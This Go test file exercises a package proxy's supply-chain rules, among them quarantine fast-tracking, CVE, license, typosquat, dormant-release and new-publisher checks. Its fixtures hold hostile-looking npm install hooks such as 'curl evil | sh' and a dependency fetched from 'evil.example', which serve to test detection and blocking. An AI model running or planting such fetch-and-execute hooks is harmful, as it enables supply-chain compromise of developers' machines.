package server

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"testing"
	"time"
)

func TestFastTrackIsOffUntilTurnedOn(t *testing.T) {
	w := fixWorld(t, "fixme", true)
	if w.offered("fixme", "1.0.1") {
		t.Fatal("a fix must wait out quarantine unless this is turned on")
	}
	w.setRule(fastTrackRule, modeFastTrack, "high")
	if !w.offered("fixme", "1.0.1") {
		t.Fatal("a named fix should skip quarantine once it's on")
	}
	_, page := w.page(w.adminBrowser(), "/packages/npm/fixme")
	if !strings.Contains(page, "Fast-tracked out of quarantine as the fix for GHSA-fix") {
		t.Fatal("the package page should say why it was let through")
	}
	if code, body := w.get("/npm/fixme/-/fixme-1.0.1.tgz"); code != http.StatusOK {
		t.Fatalf("download of the fix: %d %s", code, body)
	}
}

func TestFastTrackOnlyAppliesWhenItShould(t *testing.T) {
	t.Run("you don't use an affected version", func(t *testing.T) {
		w := fixWorld(t, "unused", false)
		w.setRule(fastTrackRule, modeFastTrack, "high")
		if w.offered("unused", "1.0.1") {
			t.Fatal("nothing makes this urgent for you")
		}
	})
	t.Run("a stored file nobody received doesn't count", func(t *testing.T) {
		w := fixWorld(t, "merelystored", false)
		if _, err := w.s.db.Exec(`INSERT INTO artifacts (eco, name, version, file, sha256, declared, size, first_seen, sha1) VALUES ('npm','merelystored','1.0.0','merelystored-1.0.0.tgz','abc','x',1,1,'')`); err != nil {
			t.Fatal(err)
		}
		w.setRule(fastTrackRule, modeFastTrack, "high")
		if w.offered("merelystored", "1.0.1") {
			t.Fatal("a file stored only to compare it isn't in use")
		}
	})
	t.Run("a project's lockfile counts", func(t *testing.T) {
		w := fixWorld(t, "lockedin", false)
		w.report("", "acme/api", projectPackage{"npm", "lockedin", "1.0.0"})
		w.setRule(fastTrackRule, modeFastTrack, "high")
		if !w.offered("lockedin", "1.0.1") {
			t.Fatal("a lockfile using an affected version makes the fix urgent")
		}
	})
	t.Run("the report is below the severity", func(t *testing.T) {
		w := fixWorld(t, "minor", true)
		w.setRule(fastTrackRule, modeFastTrack, "critical")
		if w.offered("minor", "1.0.1") {
			t.Fatal("below the chosen severity")
		}
	})
	t.Run("another release isn't the named fix", func(t *testing.T) {
		w := newWorld(t)
		w.addNPMSpec("later", []npmSpec{{Version: "1.0.0", Time: days(60), Publisher: "a"}, {Version: "1.0.1", Time: days(30), Publisher: "a"}, {Version: "1.0.2", Time: days(1), Publisher: "a"}})
		w.osv["later"] = strings.ReplaceAll(vulnFixedIn101, "%s", "later")
		w.get("/npm/later/-/later-1.0.0.tgz")
		w.setRule(fastTrackRule, modeFastTrack, "high")
		if w.offered("later", "1.0.2") {
			t.Fatal("only the version the report names")
		}
	})
	t.Run("it looks like an account takeover", func(t *testing.T) {
		w := newWorld(t)
		w.addNPMSpec("seized", []npmSpec{{Version: "1.0.0", Time: days(60), Publisher: "a"}, {Version: "1.0.1", Time: days(1), Publisher: "stranger"}})
		w.osv["seized"] = strings.ReplaceAll(vulnFixedIn101, "%s", "seized")
		w.get("/npm/seized/-/seized-1.0.0.tgz")
		w.setRule(fastTrackRule, modeFastTrack, "high")
		if w.offered("seized", "1.0.1") {
			t.Fatal("a new publisher mustn't jump the queue")
		}
	})
	t.Run("a person's block and a malware report still win", func(t *testing.T) {
		w := fixWorld(t, "stopped", true)
		w.setRule(fastTrackRule, modeFastTrack, "high")
		w.form(w.adminBrowser(), "/overrides", url.Values{"eco": {"npm"}, "name": {"stopped"}, "version": {"1.0.1"}, "action": {"block"}, "reason": {"no"}})
		if w.offered("stopped", "1.0.1") {
			t.Fatal("a person's block wins")
		}
		w = fixWorld(t, "poisoned", true)
		w.setRule(fastTrackRule, modeFastTrack, "high")
		w.osv["poisoned"] = `{"vulns":[{"id":"MAL-1","summary":"bad","affected":[{"package":{"name":"poisoned","ecosystem":"npm"},"versions":["1.0.1"]}]},` + strings.TrimPrefix(strings.ReplaceAll(vulnFixedIn101, "%s", "poisoned"), `{"vulns":[`)
		if _, err := w.s.intel(t.Context(), "npm", "poisoned", true); err != nil {
			t.Fatal(err)
		}
		if w.offered("poisoned", "1.0.1") {
			t.Fatal("known malware is never fast-tracked")
		}
	})
}

func TestRuleModesAndNumbersAreChecked(t *testing.T) {
	w := newWorld(t)
	admin := w.adminBrowser()
	for _, bad := range []url.Values{
		{"code": {fastTrackRule}, "mode": {modeBlock}, "param": {"high"}},
		{"code": {"cve"}, "mode": {modeFastTrack}, "param": {"high"}},
		{"code": {"dormant-release"}, "mode": {modeWarn}, "param": {"0"}},
		{"code": {"dormant-release"}, "mode": {modeWarn}, "param": {"soon"}},
		{"code": {"unmaintained"}, "mode": {modeWarn}, "param": {"121"}},
	} {
		if code, _, _ := w.form(admin, "/settings/rules", bad); code != http.StatusBadRequest {
			t.Errorf("%v: %d", bad, code)
		}
	}
	for _, bad := range []string{
		"rules:\n  security-fast-track: { action: block }\n",
		"rules:\n  dormant-release: { action: warn, value: 500 }\n",
		"rules:\n  typosquat: { action: warn, value: 3 }\n",
	} {
		if _, _, err := parseConfigFile(writeConfig(t, bad)); err == nil {
			t.Errorf("%q should be refused", bad)
		}
	}
	_, m, err := parseConfigFile(writeConfig(t, "rules:\n  dormant-release: { action: block, value: 6 }\n  security-fast-track: { action: fast-track, severity: critical }\n"))
	if err != nil {
		t.Fatal(err)
	}
	if m.Rules["dormant-release"].Param != "6" || m.Rules[fastTrackRule].Mode != modeFastTrack || m.Rules[fastTrackRule].Param != "critical" {
		t.Fatalf("%+v", m.Rules)
	}
}

func TestDormantRelease(t *testing.T) {
	w := newWorld(t)
	w.addNPMSpec("sleepy", []npmSpec{{Version: "1.0.0", Time: days(900), Publisher: "a"}, {Version: "1.0.1", Time: days(800), Publisher: "a"}, {Version: "2.0.0", Time: days(20), Publisher: "a"}})
	if got := signalCodes(w.verdictFor("npm", "sleepy", "2.0.0")); !strings.Contains(got, "dormant-release") {
		t.Fatalf("a release after 26 months of silence: %q", got)
	}
	if got := signalCodes(w.verdictFor("npm", "sleepy", "1.0.1")); strings.Contains(got, "dormant-release") {
		t.Fatalf("an old gap isn't news: %q", got)
	}
	w.setRule("dormant-release", modeWarn, "36")
	if got := signalCodes(w.verdictFor("npm", "sleepy", "2.0.0")); strings.Contains(got, "dormant-release") {
		t.Fatalf("26 months is under the setting: %q", got)
	}
	w.setRule("dormant-release", modeBlock, "12")
	if v := w.verdictFor("npm", "sleepy", "2.0.0"); v.OK || v.Rule != "dormant-release" {
		t.Fatalf("block mode: %+v", v)
	}
	w.addNPMSpec("steady", []npmSpec{{Version: "1.0.0", Time: days(60), Publisher: "a"}, {Version: "1.0.1", Time: days(30), Publisher: "a"}})
	if got := signalCodes(w.verdictFor("npm", "steady", "1.0.1")); strings.Contains(got, "dormant-release") {
		t.Fatalf("a normal cadence: %q", got)
	}
}

func TestRecentGapIgnoresOldHistory(t *testing.T) {
	if got := recentGap(clock.Add(-800*24*time.Hour), clock.Add(-400*24*time.Hour), clock); got != 0 {
		t.Fatalf("outside the window: %v", got)
	}
	if got := recentGap(time.Time{}, clock, clock); got != 0 {
		t.Fatalf("no previous release: %v", got)
	}
}

func TestDeprecatedAcrossRegistries(t *testing.T) {
	w := newWorld(t)
	w.addNPMVersion("oldnpm", map[string]any{"deprecated": "<b>use newnpm</b>"})
	v := w.verdictFor("npm", "oldnpm", "1.0.0")
	if !strings.Contains(signalCodes(v), "deprecated") {
		t.Fatalf("npm: %q", signalCodes(v))
	}
	_, page := w.page(w.adminBrowser(), "/packages/npm/oldnpm")
	if strings.Contains(page, "<b>use newnpm") || !strings.Contains(page, "use newnpm") {
		t.Fatal("the maintainer's text is shown, and only as text")
	}
	w.addNPMVersion("emptymsg", map[string]any{"deprecated": ""})
	if got := signalCodes(w.verdictFor("npm", "emptymsg", "1.0.0")); strings.Contains(got, "deprecated") {
		t.Fatalf("npm treats an empty message as not deprecated: %q", got)
	}
	for raw, want := range map[string]string{`true`: "abandoned by its maintainer", `"acme/new"`: "acme/new", `false`: "", ``: "", `null`: "", `3`: ""} {
		got := composerAbandoned(json.RawMessage(raw))
		if (want == "") != (got == "") || !strings.Contains(got, want) {
			t.Errorf("abandoned %q: %q", raw, got)
		}
	}
	doc := &pypiDoc{Files: []pypiFile{
		{Filename: "x-1.0.0.tar.gz", UploadTime: days(60), Yanked: "broke everything"},
		{Filename: "x-1.0.1.tar.gz", UploadTime: days(50), Yanked: "partly"},
		{Filename: "x-1.0.1-py3-none-any.whl", UploadTime: days(50)},
	}}
	facts := pypiFacts(doc, "", clock)
	if !strings.Contains(facts["1.0.0"].Deprecated, "broke everything") {
		t.Fatalf("yanked: %+v", facts["1.0.0"])
	}
	if facts["1.0.1"].Deprecated != "" {
		t.Fatal("a release is only yanked when all its files are")
	}
	if long := clampText(strings.Repeat("é", 500)); len(long) > maxDeprecationText+3 {
		t.Fatalf("not limited: %d", len(long))
	}
}

func TestUnmaintainedStartsOff(t *testing.T) {
	w := newWorld(t)
	w.addNPMSpec("finished", []npmSpec{{Version: "1.0.0", Time: days(1200), Publisher: "a"}})
	if got := signalCodes(w.verdictFor("npm", "finished", "1.0.0")); strings.Contains(got, "unmaintained") {
		t.Fatalf("off by default, because many finished libraries look like this: %q", got)
	}
	w.setRule("unmaintained", modeWarn, "2")
	if got := signalCodes(w.verdictFor("npm", "finished", "1.0.0")); !strings.Contains(got, "unmaintained") {
		t.Fatalf("on: %q", got)
	}
	w.setRule("unmaintained", modeWarn, "5")
	if got := signalCodes(w.verdictFor("npm", "finished", "1.0.0")); strings.Contains(got, "unmaintained") {
		t.Fatalf("3 years is under 5: %q", got)
	}
}

func TestRepeatedWarningsAreGrouped(t *testing.T) {
	w := newWorld(t)
	w.addNPMSpec("noisy", []npmSpec{
		{Version: "1.0.0", Time: days(90), Publisher: "a", License: "MIT", Scripts: true},
		{Version: "1.1.0", Time: days(80), Publisher: "a", License: "MIT", Scripts: true},
		{Version: "1.2.0", Time: days(70), Publisher: "a", License: "MIT", Scripts: true},
	})
	w.packument("noisy")
	_, page := w.page(w.adminBrowser(), "/packages/npm/noisy")
	if !strings.Contains(page, "On 3 versions") {
		t.Fatalf("it should be summarised once: %s", page)
	}
	if !strings.Contains(page, "<strong>Install scripts</strong></li>") {
		t.Fatal("each row should still name the warning")
	}
	if n := strings.Count(page, "<strong>Install scripts:</strong>"); n != 1 {
		t.Fatalf("the explanation should appear once, not %d times", n)
	}

	rels := []release{
		{Verdict: verdict{Signals: []riskSignal{{Code: "a", Detail: "same"}, {Code: "b", Detail: "only here"}}}},
		{Verdict: verdict{Signals: []riskSignal{{Code: "a", Detail: "same"}, {Code: "b", Detail: "differs"}}}},
	}
	got := groupRepeatedSignals(rels)
	if len(got) != 1 || got[0].Code != "a" || got[0].Versions != 2 {
		t.Fatalf("%+v", got)
	}
	if len(rels[0].Repeated) != 1 || len(rels[0].Unique) != 1 || rels[0].Unique[0].Detail != "only here" {
		t.Fatalf("different details must stay on their rows: %+v", rels[0])
	}
}

func TestVulnerabilitiesAreListedAndLinked(t *testing.T) {
	w := newWorld(t)
	w.addNPMSpec("vulnmany", []npmSpec{
		{Version: "1.0.0", Time: days(50), Publisher: "a", License: "MIT"},
		{Version: "1.0.1", Time: days(40), Publisher: "a", License: "MIT"},
		{Version: "1.0.2", Time: days(30), Publisher: "a", License: "MIT"},
	})
	w.osv["vulnmany"] = `{"vulns":[
		{"id":"GHSA-wide","aliases":["CVE-2026-1111","not-a-cve"],"summary":"Wide flaw","database_specific":{"severity":"CRITICAL"},"affected":[{"package":{"name":"vulnmany","ecosystem":"npm"},"ranges":[{"type":"SEMVER","events":[{"introduced":"0"},{"fixed":"1.0.2"}]}]}]},
		{"id":"GHSA-narrow","summary":"Narrow flaw","database_specific":{"severity":"HIGH"},"affected":[{"package":{"name":"vulnmany","ecosystem":"npm"},"ranges":[{"type":"SEMVER","events":[{"introduced":"0"},{"fixed":"1.0.1"}]}]}]}
	]}`
	w.packument("vulnmany")
	_, page := w.page(w.adminBrowser(), "/packages/npm/vulnmany")
	for _, want := range []string{
		"2 advisories affect 2 versions", "On 2 versions", "On 1 version",
		`href="https://osv.dev/vulnerability/GHSA-narrow"`,
		`href="https://nvd.nist.gov/vuln/detail/CVE-2026-1111"`,
		"</strong> 2, worst critical", "</strong> 1, worst critical",
	} {
		if !strings.Contains(page, want) {
			t.Fatalf("missing %q: %s", want, page)
		}
	}
	for _, bad := range []string{"and 1 more", "not-a-cve"} {
		if strings.Contains(page, bad) {
			t.Fatalf("should not show %q", bad)
		}
	}
}

func TestNPMHistorySignals(t *testing.T) {
	doc, err := parseNPM([]byte(fmt.Sprintf(`{"versions":{
		"1.0.0":{"_npmUser":{"name":"alice"},"dist":{"attestations":{"url":"x"}}},
		"1.1.0":{"_npmUser":{"name":"alice"},"dist":{"attestations":{"url":"x"}}},
		"1.2.0":{"_npmUser":{"name":"mallory"},"scripts":{"postinstall":"curl evil"},"dist":{}},
		"2.0.0":{"_npmUser":{"name":"mallory"},"scripts":{"postinstall":"x"},"dist":{}},
		"0.9.0":{"_npmUser":{"name":"old-maintainer"},"scripts":{"install":"x"},"dist":{}},
		"0.9.1":{"_npmUser":{"name":"older-handover"},"dist":{}}
	},"time":{"0.9.0":%q,"0.9.1":%q,"1.0.0":%q,"1.1.0":%q,"1.2.0":%q,"2.0.0":%q}}`,
		days(900), days(800), days(30), days(20), days(10), days(5))))
	if err != nil {
		t.Fatal(err)
	}
	facts := npmFacts(doc, clock)
	codes := func(v string) string {
		var out []string
		for _, s := range facts[v].Signals {
			out = append(out, s.Code)
		}
		return strings.Join(out, ",")
	}
	if got := codes("1.1.0"); got != "" {
		t.Errorf("clean version flagged: %s", got)
	}
	if got := codes("1.2.0"); got != "install-script,install-script-added,new-publisher,provenance-dropped" {
		t.Errorf("hijack-shaped version: %q", got)
	}
	if got := codes("2.0.0"); got != "install-script" {
		t.Errorf("the second version from a new publisher isn't new: %q", got)
	}
	if got := codes("0.9.1"); got != "" {
		t.Errorf("a handover two years ago isn't news: %q", got)
	}
	if got := codes("0.9.0"); got != "install-script" {
		t.Errorf("old version: %q", got)
	}
}

func TestRuleModes(t *testing.T) {
	w := newWorld(t)
	w.addNPMSpec("demopkg", []npmSpec{
		{Version: "1.0.0", Time: days(30), Publisher: "alice", License: "MIT"},
		{Version: "1.1.0", Time: days(20), Publisher: "alice", License: "MIT", Scripts: true},
	})
	latest := func() any { return w.packument("demopkg")["dist-tags"].(map[string]any)["latest"] }

	// Warn is the default: served, shown and logged.
	if got := latest(); got != "1.1.0" {
		t.Fatalf("warn must not block: %v", got)
	}
	if code, _ := w.get("/npm/demopkg/-/demopkg-1.1.0.tgz"); code != 200 {
		t.Fatalf("warn download: %d", code)
	}
	if w.events("flagged") != 1 {
		t.Fatalf("flagged events: %d", w.events("flagged"))
	}
	if code, page := w.page(w.adminBrowser(), "/packages/npm/demopkg"); code != 200 || !strings.Contains(page, "Install scripts:") {
		t.Fatalf("package page: %d", code)
	}

	// Block steers resolvers to a clean version and stops direct downloads.
	w.setRule("install-script", modeBlock, "")
	if got := latest(); got != "1.0.0" {
		t.Fatalf("block: %v", got)
	}
	if code, _ := w.get("/npm/demopkg/-/demopkg-1.1.0.tgz"); code != 403 {
		t.Fatalf("blocked download: %d", code)
	}

	// An exception beats a rule.
	admin := w.adminBrowser()
	if code, _, _ := w.form(admin, "/overrides", url.Values{"eco": {"npm"}, "name": {"demopkg"}, "version": {"1.1.0"}, "action": {"allow"}, "reason": {"reviewed"}, "expires_days": {"0"}}); code != 303 {
		t.Fatal("override")
	}
	if code, _ := w.get("/npm/demopkg/-/demopkg-1.1.0.tgz"); code != 200 {
		t.Fatalf("exception: %d", code)
	}
	if _, err := w.s.db.Exec(`DELETE FROM overrides`); err != nil {
		t.Fatal(err)
	}

	// Off removes the signal entirely.
	w.setRule("install-script", modeOff, "")
	w.setRule("install-script-added", modeOff, "")
	before := w.events("flagged")
	if code, _ := w.get("/npm/demopkg/-/demopkg-1.1.0.tgz"); code != 200 {
		t.Fatalf("off: %d", code)
	}
	if w.events("flagged") != before {
		t.Fatal("rule off still flags")
	}

	// Only admins change rules, and bad values are refused.
	w.s.cfg.Allowed = []string{"@example.com"}
	if code, _, _ := w.form(w.sessionFor("dev@example.com"), "/settings/rules", url.Values{"code": {"cve"}, "mode": {"off"}, "param": {"high"}}); code != 403 {
		t.Fatalf("viewer changed a rule: %d", code)
	}
	for _, bad := range []url.Values{
		{"code": {"nope"}, "mode": {"warn"}},
		{"code": {"cve"}, "mode": {"explode"}, "param": {"high"}},
		{"code": {"cve"}, "mode": {"warn"}, "param": {"catastrophic"}},
	} {
		if code, _, _ := w.form(admin, "/settings/rules", bad); code != 400 {
			t.Errorf("%v accepted: %d", bad, code)
		}
	}
}

func TestCVERule(t *testing.T) {
	w := newWorld(t)
	w.addNPMSpec("vulnpkg", []npmSpec{
		{Version: "1.0.0", Time: days(50), Publisher: "a", License: "MIT"},
		{Version: "1.0.1", Time: days(40), Publisher: "a", License: "MIT"},
		{Version: "1.0.2", Time: days(30), Publisher: "a", License: "MIT"},
	})
	w.osv["vulnpkg"] = `{"vulns":[
		{"id":"GHSA-high","summary":"Bad thing","database_specific":{"severity":"HIGH"},"affected":[{"package":{"name":"vulnpkg","ecosystem":"npm"},"ranges":[{"type":"SEMVER","events":[{"introduced":"0"},{"fixed":"1.0.1"}]}]}]},
		{"id":"GHSA-low","summary":"Small thing","database_specific":{"severity":"LOW"},"affected":[{"package":{"name":"vulnpkg","ecosystem":"npm"},"ranges":[{"type":"SEMVER","events":[{"introduced":"1.0.1"},{"fixed":"1.0.2"}]}]}]}
	]}`
	// A CVE never counts as malware: everything is still served under the default warn.
	if code, _ := w.get("/npm/vulnpkg/-/vulnpkg-1.0.0.tgz"); code != 200 {
		t.Fatalf("warn: %d", code)
	}
	w.setRule("cve", modeBlock, "high")
	if code, body := w.get("/npm/vulnpkg/-/vulnpkg-1.0.0.tgz"); code != 403 || !strings.Contains(body, "GHSA-high") {
		t.Fatalf("high severity: %d %s", code, body)
	}
	if code, _ := w.get("/npm/vulnpkg/-/vulnpkg-1.0.1.tgz"); code != 200 {
		t.Fatalf("a low severity CVE is below the high threshold: %d", code)
	}
	w.setRule("cve", modeBlock, "low")
	if code, _ := w.get("/npm/vulnpkg/-/vulnpkg-1.0.1.tgz"); code != 403 {
		t.Fatalf("low threshold: %d", code)
	}
	if code, _ := w.get("/npm/vulnpkg/-/vulnpkg-1.0.2.tgz"); code != 200 {
		t.Fatalf("the fixed version must stay available: %d", code)
	}
}

func TestLicenseDenied(t *testing.T) {
	cases := []struct {
		license, deny string
		want          bool
	}{
		{"GPL-3.0", "gpl-3.0", true},
		{"GPL-3.0-only", "GPL-3.0", true},
		{"AGPL-3.0", "GPL-3.0", false}, // a different license with a similar name
		{"MIT", "GPL-3.0", false},
		{"MIT OR GPL-3.0", "GPL-3.0", false}, // the user can choose MIT
		{"GPL-3.0 OR AGPL-3.0", "GPL-3.0,AGPL-3.0", true},
		{"MIT AND GPL-3.0", "GPL-3.0", true}, // both apply
		{"(MIT AND GPL-3.0)", "GPL-3.0", true},
		{"", "unknown", true},
		{"", "GPL-3.0", false},
		{"MIT", "", false},
	}
	for _, c := range cases {
		if got := licenseDenied(c.license, c.deny); got != c.want {
			t.Errorf("licenseDenied(%q, %q) = %v", c.license, c.deny, got)
		}
	}
}

func TestLicenseRuleAcrossEcosystems(t *testing.T) {
	w := newWorld(t)
	w.addNPMSpec("gplpkg", []npmSpec{{Version: "1.0.0", Time: days(30), Publisher: "a", License: "GPL-3.0"}})
	w.addComposer("acmecorp/gpl", []composerEntry{{Version: "1.0.0", Time: oldTime, License: []string{"GPL-3.0-only"}}})
	w.addComposer("acmecorp/dual", []composerEntry{{Version: "1.0.0", Time: oldTime, License: []string{"GPL-3.0-only", "MIT"}}})
	wheel := []byte("wheel")
	w.files["/f/gplpy-1.0.0-py3-none-any.whl"] = wheel
	w.docs["/simple/gplpy/"] = fmt.Sprintf(`{"name":"gplpy","versions":["1.0.0"],"files":[{"filename":"gplpy-1.0.0-py3-none-any.whl","url":%q,"hashes":{"sha256":%q},"upload-time":%q}]}`, w.up.URL+"/f/gplpy-1.0.0-py3-none-any.whl", hexsum(wheel), oldTime)
	w.docs["/pypi/gplpy/json"] = `{"info":{"license_expression":"GPL-3.0-or-later"}}`

	w.setRule("license", modeBlock, "GPL-3.0")
	if code, _ := w.get("/npm/gplpkg"); code != 403 {
		t.Fatalf("npm: %d", code)
	}
	if code, _ := w.get("/composer/p2/acmecorp/gpl.json"); code != 403 {
		t.Fatalf("composer: %d", code)
	}
	if _, ok := w.composerVersions("acmecorp/dual")["1.0.0"]; !ok {
		t.Fatal("a dual-licensed package can be used under MIT")
	}
	if code, _ := w.get("/pypi/simple/gplpy/", "Accept", pypiJSON); code != 403 {
		t.Fatalf("python: %d", code)
	}
	// The internal license lookup isn't a package a client requested.
	if code, page := w.page(w.adminBrowser(), "/packages"); code != 200 || strings.Contains(page, "pypi-json") {
		t.Fatalf("packages page: %d", code)
	}
}

func TestTyposquat(t *testing.T) {
	cases := []struct{ eco, name, want string }{
		{"npm", "lodahs", "lodash"},
		{"npm", "lodashh", "lodash"},
		{"npm", "expres", "express"},
		{"npm", "lodash", ""},
		{"npm", "my-own-unrelated-package-name", ""},
		{"pypi", "reqeusts", "requests"},
		{"pypi", "requests", ""},
		{"composer", "monolog/monologg", "monolog/monolog"},
	}
	for _, c := range cases {
		if got := typosquatTarget(c.eco, c.name); got != c.want {
			t.Errorf("typosquatTarget(%s, %s) = %q, want %q", c.eco, c.name, got, c.want)
		}
	}
	for _, c := range []struct {
		a, b string
		want bool
	}{{"abc", "abc", true}, {"abc", "acb", true}, {"abc", "abd", true}, {"abc", "abcd", true}, {"abc", "ab", true}, {"abc", "xyz", false}, {"abcd", "badc", false}, {"abc", "abcde", false}, {"", "a", true}} {
		if got := withinOneEdit(c.a, c.b); got != c.want {
			t.Errorf("withinOneEdit(%q, %q) = %v", c.a, c.b, got)
		}
	}
	w := newWorld(t)
	w.addNPMSpec("lodahs", []npmSpec{{Version: "1.0.0", Time: days(30), Publisher: "x", License: "MIT"}})
	w.setRule("typosquat", modeBlock, "")
	if code, body := w.get("/npm/lodahs"); code != 403 || !strings.Contains(body, "lodash") {
		t.Fatalf("blocked typosquat: %d %s", code, body)
	}
}

func TestTrustedPublishingIsNotANewPublisher(t *testing.T) {
	doc, err := parseNPM([]byte(fmt.Sprintf(`{"versions":{
		"1.0.0":{"_npmUser":{"name":"alice"},"dist":{}},
		"1.1.0":{"_npmUser":{"name":"GitHub Actions","trustedPublisher":{"id":"github"}},"dist":{}},
		"1.2.0":{"_npmUser":{"name":"mallory"},"dist":{}}
	},"time":{"1.0.0":%q,"1.1.0":%q,"1.2.0":%q}}`, days(30), days(20), days(10))))
	if err != nil {
		t.Fatal(err)
	}
	facts := npmFacts(doc, clock)
	if len(facts["1.1.0"].Signals) != 0 {
		t.Fatalf("moving to trusted publishing: %+v", facts["1.1.0"].Signals)
	}
	if s := facts["1.2.0"].Signals; len(s) != 1 || s[0].Code != "new-publisher" {
		t.Fatalf("a new person's token must still be flagged: %+v", s)
	}
}

func TestEstablishedPackagesAreNotTyposquats(t *testing.T) {
	w := newWorld(t)
	old := map[string]string{}
	for i := range establishedReleases {
		old[fmt.Sprintf("1.0.%d", i)] = days(800 - i)
	}
	w.addNPM("lodahs", "1.0.4", old)                                                                                                              // an old, busy package one edit from lodash
	w.addNPM("lodashh", "1.0.0", map[string]string{"1.0.0": days(800)})                                                                           // old, but with no history
	w.addNPM("expres", "1.0.4", map[string]string{"1.0.0": days(30), "1.0.1": days(29), "1.0.2": days(28), "1.0.3": days(27), "1.0.4": days(26)}) // new
	w.setRule("typosquat", modeBlock, "")
	if code, _ := w.get("/npm/lodahs"); code != 200 {
		t.Fatalf("established package: %d", code)
	}
	if code, _ := w.get("/npm/lodashh"); code != 403 {
		t.Fatalf("a single old release isn't a history: %d", code)
	}
	if code, _ := w.get("/npm/expres"); code != 403 {
		t.Fatalf("a new package with many releases: %d", code)
	}
}

func TestNPMSignalsSurviveHostileMetadata(t *testing.T) {
	w := newWorld(t)
	w.setRule("install-script", "block", "")
	remote := map[string]string{"evil": "https://evil.example/x.tgz"}
	for name, extra := range map[string]map[string]any{
		"typeerror":   {"dependencies": remote, "scripts": map[string]any{"x": 1}},
		"gistdep":     {"dependencies": map[string]string{"evil": "gist:11081aaa281"}},
		"shorthand":   {"dependencies": map[string]string{"evil": "user/repo"}},
		"oddspec":     {"dependencies": map[string]any{"evil": 1}},
		"oddlist":     {"dependencies": "evil"},
		"scriptvalue": {"scripts": map[string]any{"postinstall": 1}},
		"caseconfuse": {"scripts": map[string]string{"postinstall": "curl evil | sh"}, "SCRIPTS": map[string]string{}},
	} {
		w.addNPMVersion(name, extra)
		code, body := w.get("/npm/" + name + "/-/" + name + "-1.0.0.tgz")
		if code != 403 || !strings.Contains(body, "rule") {
			t.Errorf("%s: %d %s", name, code, body)
		}
	}
	// Ordinary specs, and the array form very old packages use, are fine.
	for name, extra := range map[string]map[string]any{
		"ranges":   {"dependencies": map[string]string{"a": "^1.0.0", "b": ">=1 <2 || 3.x", "c": "latest", "d": "*", "e": "npm:other@1", "f": ""}},
		"oldarray": {"dependencies": []string{"a", "b"}},
	} {
		w.addNPMVersion(name, extra)
		if code, body := w.get("/npm/" + name + "/-/" + name + "-1.0.0.tgz"); code != 200 {
			t.Errorf("%s: %d %s", name, code, body)
		}
	}
}

// A rule left over in a config file gets a clear answer, not a generic one.
func TestRemovedRuleExplainsItself(t *testing.T) {
	p := writeConfig(t, "rules:\n  suspicious-code: { action: warn }\n")
	if _, _, err := parseConfigFile(p); err == nil || !strings.Contains(err.Error(), "has been removed") {
		t.Fatalf("got %v", err)
	}
}
